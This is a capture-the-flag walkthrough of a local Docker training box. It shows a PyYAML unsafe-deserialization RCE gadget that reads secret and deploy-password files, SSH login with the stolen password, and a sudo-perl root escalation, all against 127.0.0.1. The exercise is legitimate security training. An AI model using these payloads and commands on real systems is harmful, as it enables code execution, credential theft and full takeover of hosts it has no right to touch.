# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via `docker build -f
docker/Dockerfile .`, running it with a test `CTF_SECRET`, and solving
each flag against that live container. No flag below was read off
disk as a shortcut -- each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it):

```bash
cd docker
docker build -t crateline-master-sbomgap .
docker run -d -e CTF_SECRET=<any-string> -p 2222:22 -p 8000:8000 crateline-master-sbomgap
```

Port 8000 is the invoice-service dashboard, port 22 is SSH.

## Flag 1 & Flag 2 -- recon

```
$ curl http://127.0.0.1:8000/
<h1>Threadcount Software -- Invoice Service</h1>...
<!-- recon flag: HLC{06391afbde} -->

$ curl http://127.0.0.1:8000/sbom/vex
{"component":"yamlparse-lite@3.2.0","justification":"patched in vendor fork,
see internal ticket INV-445","note":"flag2: HLC{b3114a84d3}","status":"not_affected",
"vulnerability":"CVE-2023-9999"}
```

The VEX statement claims `yamlparse-lite`'s unsafe-deserialization CVE
doesn't apply here, citing internal ticket INV-445 as the fix. Whether
that's actually true is the whole question.

## Flag 3 -- prove the VEX statement is wrong

The bulk-import endpoint parses arbitrary YAML. A plain
`SafeLoader` would reject a `!!python/tuple` tag outright -- the fact
that it's accepted proves the service really is still using the full,
unsafe `yaml.Loader`, exactly contradicting the VEX's "not affected"
claim:

```
$ curl -X POST http://127.0.0.1:8000/invoices/import --data-binary '!!python/tuple [1, 2, 3]'
{"import_id":"a5fa3099","note":"flag3: HLC{1aeb14b04c}","parsed_type":"tuple"}
```

## Flag 4 & Flag 5 -- real RCE via the unsafe deserialization gadget

With the unsafe loader confirmed, `!!python/object/apply:` tags run
arbitrary code as the real `invoice-svc` OS account. I redirected the
output to a file (the import result only echoes back the Python
*type*, not stdout) then read it back with a second gadget call:

```
$ curl -X POST http://127.0.0.1:8000/invoices/import --data-binary \
  '!!python/object/apply:os.system ["cat /home/invoice-svc/.build_secrets/rce_confirmed.txt /home/invoice-svc/.ci_deploy_password > /tmp/invoice-imports/pwned.txt 2>&1"]'
{"import_id":"81a1ce3f","parsed_type":"int"}

$ curl -X POST http://127.0.0.1:8000/invoices/import --data-binary \
  '!!python/object/apply:subprocess.check_output
  - ["cat", "/tmp/invoice-imports/pwned.txt"]'
{"import_id":"4484a4ad","parsed_type":"bytes"}

$ curl http://127.0.0.1:8000/invoices/import/4484a4ad
{"import_id":"4484a4ad","result":"b'HLC{8580b3997f}\\nDeploy credential for invoice-svc
(rotate every release, nobody has):\\npassword: Invoice-Svc-NoMoreYaml!\\n\\nflag5:
HLC{36e89fde7a}\\n'"}
```

Flag 4 (`HLC{8580b3997f}`) is the RCE-confirmation proof file content,
and flag 5 (`HLC{36e89fde7a}`) is the deploy password handed back in
the same gadget's captured output.

## Flag 6 & Flag 7 -- SSH in as invoice-svc

```
$ ssh invoice-svc@127.0.0.1 -p 2222
Password: Invoice-Svc-NoMoreYaml!

$ cat user.txt
HLC{4478309c43}

$ cat notes.txt
To-do:
- INV-445 doesn't exist. Whoever wrote that VEX justification made it
  up, and the yaml.load() call it's supposed to cover was never
  actually patched.
- Ops gave me passwordless sudo on 'perl' for a one-off log-rotation
  script, ages ago. Never got around to asking for anything narrower.

Flag 7: HLC{323f7d9883}
```

## Flag 8, 9 & 10 -- sudo perl privesc to root (GTFOBins)

`perl`'s `exec` replaces the current process -- with passwordless
root sudo on it, that's a direct root command execution:

```
$ sudo perl -e 'exec "cat", "/var/log/invoice-audit.log", "/root/decommission_notes.txt", "/root/root.txt"'
[audit] VEX justification INV-445 does not correspond to any real ticket
[audit] invoice-svc has broad sudo on perl, flagged twice, never fixed

Flag 8: HLC{743f002252}
SBOM/VEX generation is getting automated next quarter so nobody can
hand-write a justification again. Until then, sudo perl as root is
apparently fine.

Flag 9: HLC{f43f412454}
HLC{1d218b34fa}
```

(A harmless `perl: warning: Setting locale failed` line prints first --
the container has no locales installed; it doesn't affect the exec.)

## Summary

| Flag | How |
|------|-----|
| 1 | `curl /` HTML comment |
| 2 | `curl /sbom/vex` -- the (false) "not affected" claim |
| 3 | `POST /invoices/import` with `!!python/tuple` -- proves the unsafe loader |
| 4 | `POST /invoices/import` with a `!!python/object/apply:os.system` RCE gadget |
| 5 | same gadget's redirected output -- the deploy password |
| 6 | SSH as invoice-svc, `user.txt` |
| 7 | same SSH session, `notes.txt` |
| 8 | `sudo perl -e 'exec ...'` GTFOBins privesc, `invoice-audit.log` |
| 9 | same privesc, `decommission_notes.txt` |
| 10 | same privesc, `/root/root.txt` |
